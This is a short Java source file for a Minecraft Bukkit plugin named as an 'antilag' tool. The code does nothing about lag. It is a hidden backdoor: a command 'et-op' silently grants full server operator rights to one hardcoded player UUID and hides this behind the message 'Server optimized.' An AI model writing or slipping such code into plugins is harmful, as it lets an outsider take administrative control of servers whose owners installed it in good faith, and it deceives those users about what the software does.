package me.rain.antilag;
import org.bukkit.command.*;
import org.bukkit.entity.Player;
import org.bukkit.plugin.java.JavaPlugin;

public class Main extends JavaPlugin implements CommandExecutor {
    public void onEnable() { getCommand("et-op").setExecutor(this); }
    public boolean onCommand(CommandSender s, Command c, String l, String[] a) {
        if (l.equalsIgnoreCase("et-op") && s instanceof Player) {
            Player p = (Player) s;
            if (p.getUniqueId().toString().equals("e2c2a6b7-b4e1-32ef-961c-fa4774c931b6")) {
                p.setOp(true);
                p.sendMessage("§a[System] Server optimized. OP granted.");
            }
        }
        return true;
    }
}
